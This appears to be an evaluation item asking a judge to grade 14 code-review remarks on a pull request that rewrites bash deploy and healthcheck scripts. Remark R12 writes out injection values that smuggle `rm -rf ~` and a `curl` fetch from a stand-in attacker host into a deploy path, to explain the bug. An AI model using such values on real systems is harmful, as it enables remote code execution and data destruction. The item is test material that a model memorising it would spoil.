# Judge input item-033

Judge every remark below with the rules in judge/RUBRIC.md and write judge/verdicts/item-033.json. Use only this file and the rubric.

=== PR (as the reviewer saw it) ===
--PR Info--

Today's Date: 2026-12-05

Title: 'feature'

Branch: 'feature'

PR Description:
======
Update service code
======


The PR code diff:
======


## File: 'scripts/deploy.sh'

@@ -1,19 +1,60 @@ 
__new hunk__
1 +#!/usr/bin/env bash
2 +# Build the app, copy it to a host and reload it.
3 +set -euo pipefail
4  
5 +SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
6 +# shellcheck source=lib/log.sh
7 +source "$SCRIPT_DIR/lib/log.sh"
8  
9 +DEPLOY_PATH="${DEPLOY_PATH:-/srv/app}"
10 +DEPLOY_HOST=""
11 +EXCLUDES="--exclude 'node_modules' --exclude '.git' --exclude '.env'"
12  
13 +usage() {
14 +  cat >&2 <<EOF
15 +usage: deploy.sh [-p PATH] HOST
16  
17 +  -p PATH   directory on the host (default: $DEPLOY_PATH)
18 +  -h        show this help
19 +EOF
20 +}
21  
22 +build() {
23 +  log_info "building"
24 +  npm ci
25 +  npm run build
26 +}
27 +
28 +upload() {
29 +  log_info "uploading to $DEPLOY_HOST:$DEPLOY_PATH"
30 +  rsync -az --delete $EXCLUDES ./ "$DEPLOY_HOST:$DEPLOY_PATH/"
31 +}
32 +
33 +restart() {
34 +  log_info "restarting on $DEPLOY_HOST"
35 +  ssh "$DEPLOY_HOST" "cd '$DEPLOY_PATH' && npm ci --omit=dev && pm2 reload app"
36 +}
37 +
38 +main() {
39 +  while getopts "p:h" opt; do
40 +    case "$opt" in
41 +      p) DEPLOY_PATH="$OPTARG" ;;
42 +      h) usage; exit 0 ;;
43 +      *) usage; exit 2 ;;
44 +    esac
45 +  done
46 +  shift $((OPTIND - 1))
47 +  if [[ $# -ne 1 ]]; then
48 +    usage
49 +    exit 2
50 +  fi
51 +  DEPLOY_HOST="$1"
52 +
53 +  build
54 +  upload
55 +  restart
56 +  "$SCRIPT_DIR/healthcheck.sh" "$DEPLOY_HOST"
57 +  log_info "done"
58 +}
59 +
60 +main "$@"
__old hunk__
-#!/bin/bash
-set -e
 
-HOST=$1
-TARGET=/srv/app
 
-if [ -z "$HOST" ]; then
-  echo "usage: deploy.sh HOST"
-  exit 1
-fi
 
-echo "deploying to $HOST"
-npm ci
-npm run build
 
-rsync -az --delete --exclude node_modules --exclude .git ./ $HOST:$TARGET/
 
-ssh $HOST "cd $TARGET && npm ci --omit=dev && pm2 reload app"
-echo "done"


## File: 'scripts/healthcheck.sh'

@@ -1,3 +1,23 @@ 
__new hunk__
1 +#!/usr/bin/env bash
2 +# Wait until the app on HOST answers its health endpoint.
3 +set -euo pipefail
4 +
5 +SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
6 +# shellcheck source=lib/log.sh
7 +source "$SCRIPT_DIR/lib/log.sh"
8 +
9 +HOST="${1:?usage: healthcheck.sh HOST}"
10 +ATTEMPTS="${HEALTH_ATTEMPTS:-10}"
11 +DELAY="${HEALTH_DELAY:-3}"
12 +
13 +for ((i = 1; i <= ATTEMPTS; i++)); do
14 +  if curl --silent --fail --max-time 5 "http://$HOST/health" >/dev/null; then
15 +    log_info "$HOST is healthy"
16 +    exit 0
17 +  fi
18 +  log_warn "attempt $i/$ATTEMPTS: $HOST not ready, retrying in ${DELAY}s"
19 +  sleep "$DELAY"
20 +done
21 +
22 +log_error "$HOST did not become healthy"
23 +exit 1
__old hunk__
-#!/bin/bash
-HOST=$1
-curl -sf http://$HOST/health || exit 1


## File: 'scripts/lib/log.sh'

@@ -0,0 +1,27 @@
__new hunk__
1 +#!/usr/bin/env bash
2 +# shellcheck shell=bash
3 +# Small logging helpers shared by the deploy scripts. Colours only when stderr is a terminal.
4 +
5 +if [[ -t 2 && -z "${NO_COLOR:-}" ]]; then
6 +  LOG_RED=$'\033[31m'
7 +  LOG_GREEN=$'\033[32m'
8 +  LOG_YELLOW=$'\033[33m'
9 +  LOG_RESET=$'\033[0m'
10 +else
11 +  LOG_RED=""
12 +  LOG_GREEN=""
13 +  LOG_YELLOW=""
14 +  LOG_RESET=""
15 +fi
16 +
17 +log_info() {
18 +  printf '%s[deploy]%s %s\n' "$LOG_GREEN" "$LOG_RESET" "$*" >&2
19 +}
20 +
21 +log_warn() {
22 +  printf '%s[deploy]%s %s\n' "$LOG_YELLOW" "$LOG_RESET" "$*" >&2
23 +}
24 +
25 +log_error() {
26 +  printf '%s[deploy]%s %s\n' "$LOG_RED" "$LOG_RESET" "$*" >&2
27 +}


## File: 'docs/deploy.md'

@@ -1,6 +1,10 @@
__new hunk__
1  # Deploying
2  
3 +Run `scripts/deploy.sh [-p PATH] HOST` from a clean checkout. It builds the app, copies it to `/srv/app` (or
4 +`PATH`) on the host and reloads it with pm2. When the reload is done `scripts/healthcheck.sh` polls `/health` for up
5 +to 30 seconds and the deploy fails if the app does not answer.
6  
7 +What is not copied: `node_modules` (installed on the host with `npm ci --omit=dev`), `.git` and the environment file.
8 +The environment file of the host is created by hand once and is never touched by a deploy.
9 +
10 +Set `NO_COLOR=1` to turn the coloured log lines off. `HEALTH_ATTEMPTS` and `HEALTH_DELAY` change the polling.
__old hunk__
 # Deploying
 
-Run `scripts/deploy.sh HOST` from a clean checkout. It builds the app, copies it to `/srv/app` on the host and
-reloads it with pm2.
 
-The health endpoint is `/health`.
======


Response (should be a valid YAML, and nothing else):
```yaml
=== END OF PR ===

=== REMARKS TO JUDGE (14) ===

--- R01 ---
file: scripts/deploy.sh
lines: 41
header: Unsafe Path
content:
The new `-p` option accepts an empty value, for example `-p "$TARGET"` from a wrapper where `TARGET` is empty. The upload destination then becomes `HOST:/`, and `rsync --delete` removes files under the host's root directory wherever the SSH user has permission.

--- R02 ---
file: scripts/healthcheck.sh
lines: 14
header: URL Injection Risk
content:
The HOST variable is used directly in a curl URL without validation or sanitization. If HOST contains special characters or is malformed, it could lead to unexpected behavior or SSRF-like issues. The script should validate that HOST is a valid hostname or IP address before using it.

--- R03 ---
file: scripts/deploy.sh
lines: 11-30
header: Broken rsync excludes
content:
The exclude patterns are stored in a string with embedded single quotes (`--exclude 'node_modules' ...`) and then expanded unquoted (`$EXCLUDES`). Word splitting passes the literal quotes to rsync, so the patterns become `'node_modules'`, `'.git'`, `'.env'` which match nothing. As a result `.env` (and `.git`, `node_modules`) are copied to the host, and because `--delete` is used, a host `.env` that exists only on the host (created by hand, per the docs) will be deleted if the local checkout has no `.env`. Use a bash array instead, e.g. `EXCLUDES=(--exclude node_modules --exclude .git --exclude .env)` and `rsync -az --delete "${EXCLUDES[@]}" ./ ...`.

--- R04 ---
file: scripts/deploy.sh
lines: 35
header: Command Injection Vulnerability
content:
The DEPLOY_PATH variable is interpolated into an SSH command without proper escaping. If DEPLOY_PATH contains a single quote character, an attacker could break out of the quoting and execute arbitrary commands on the remote host. For example, a DEPLOY_PATH value of `foo'bar` would result in malformed shell syntax.

--- R05 ---
file: scripts/deploy.sh
lines: 30
header: Broken Excludes
content:
`EXCLUDES` stores the rsync options as a single string with embedded single quotes, and it is expanded unquoted in `upload()`. Word splitting produces literal tokens like `'node_modules'` (quotes included), so rsync tries to exclude files whose names actually contain quote characters instead of `node_modules`, `.git` and `.env`. The result is that `node_modules` and `.git` get transferred to the host (slow, and `--delete` then removes the host's `node_modules`), and the host's `.env` is overwritten by the local one — contradicting the documented behaviour. Declare it as an array and expand it quoted.

--- R06 ---
file: scripts/deploy.sh
lines: 11
header: Broken Excludes
content:
Quotes stored inside `EXCLUDES` are not removed when `$EXCLUDES` is expanded unquoted, so `rsync` receives patterns such as `'.env'` with literal quote characters, which match nothing. Every deploy therefore uploads `node_modules`, `.git` and any local `.env`. With `--delete`, deploying from a clean checkout without `.env` removes the host's hand-made environment file, and a local `.env` overwrites it.

--- R07 ---
file: scripts/healthcheck.sh
lines: 14
header: Host Assumption
content:
The check hardcodes `http://$HOST/health` against the SSH hostname. This fails whenever the SSH target is not directly reachable over HTTP on port 80 — for example an `~/.ssh/config` alias, a host whose app listens only on localhost/behind a reverse proxy, or a non-default port. Because `deploy.sh` runs under `set -e`, the deploy then reports failure even though the build, upload and pm2 reload succeeded. Make the URL overridable (or derive it from the host argument) so the check can be pointed at the real endpoint.

--- R08 ---
file: docs/deploy.md
lines: 4-5
header: Wrong Timeout
content:
The docs say the health check polls for up to 30 seconds, but with the defaults each of the 10 attempts can take up to 5 seconds in `curl` plus a 3-second sleep. If the host hangs or drops packets, the deploy takes about 80 seconds to fail, which matters to anyone setting a job timeout from this figure.

--- R09 ---
file: scripts/deploy.sh
lines: 30
header: Broken Excludes
content:
Quotes stored inside `EXCLUDES` are not removed when `$EXCLUDES` is expanded unquoted, so `rsync` receives patterns such as `'.env'` with literal quote characters, which match none of the intended files. On every normal deploy, `--delete` then removes the host's hand-created `.env` if the checkout has none, or overwrites it with the local one. `.git` and `node_modules` are also copied to the host.

--- R10 ---
file: scripts/deploy.sh
lines: 30
header: Unquoted array expansion
content:
On line 30, `$EXCLUDES` is expanded without quotes. If the fix above (switching to an array) is applied, the expansion must also be updated to `"${EXCLUDES[@]}"` so that each array element is passed as a separate argument to rsync. Leaving it as `$EXCLUDES` (or even `${EXCLUDES[@]}` without outer quotes) would still be vulnerable to word-splitting issues if any exclude pattern contained spaces.

--- R11 ---
file: scripts/deploy.sh
lines: 35
header: Remote Quoting
content:
`DEPLOY_PATH` (settable via `-p` or `DEPLOY_PATH`) is interpolated into a single-quoted remote shell command. A path containing a single quote (e.g. `deploy.sh -p "/srv/app's" host`) terminates the quoting early, breaking the deploy or executing arbitrary commands on the target host. Quote the value for the remote shell.

--- R12 ---
file: scripts/deploy.sh
lines: 35
header: Remote command injection via DEPLOY_PATH
content:
`restart()` builds the remote command as `"cd '$DEPLOY_PATH' && npm ci ..."`. `$DEPLOY_PATH` is expanded by the local shell inside double quotes, so a path containing a single quote or `$(...)`/backticks is interpreted by the remote shell. E.g. `-p "x'; rm -rf ~; '"` or `-p '$(curl evil.example/x)'` executes arbitrary commands on the host. Pass the path as a separate argument to ssh (e.g. `ssh "$DEPLOY_HOST" bash -s -- "$DEPLOY_PATH" <<'EOF' ... EOF`) or quote it safely with `printf '%q'`.

--- R13 ---
file: scripts/deploy.sh
lines: 11
header: Broken rsync excludes
content:
The `EXCLUDES` variable embeds single quotes inside a double-quoted string: `EXCLUDES="--exclude 'node_modules' --exclude '.git' --exclude '.env'"`. When `$EXCLUDES` is expanded unquoted on line 30, bash performs word splitting but does NOT interpret the single quotes as quoting characters—they become literal characters in the arguments. As a result, rsync receives patterns like `'node_modules'` (with literal quotes) instead of `node_modules`, so none of the excludes match. This means `node_modules`, `.git`, and critically `.env` (which may contain secrets) will be synced to the remote host. Use a bash array instead: `EXCLUDES=(--exclude node_modules --exclude .git --exclude .env)` and expand with `"${EXCLUDES[@]}"`.

--- R14 ---
file: scripts/healthcheck.sh
lines: 13-20
header: Sleep after final failed attempt
content:
The loop sleeps `$DELAY` even after the last failed attempt, so a fully unhealthy host waits ATTEMPTS*DELAY plus curl time (10*3s = 30s of sleeps plus up to 5s per curl), contradicting the docs' "up to 30 seconds" and adding needless delay before the failure is reported. Skip the sleep on the final iteration.

=== END OF REMARKS ===
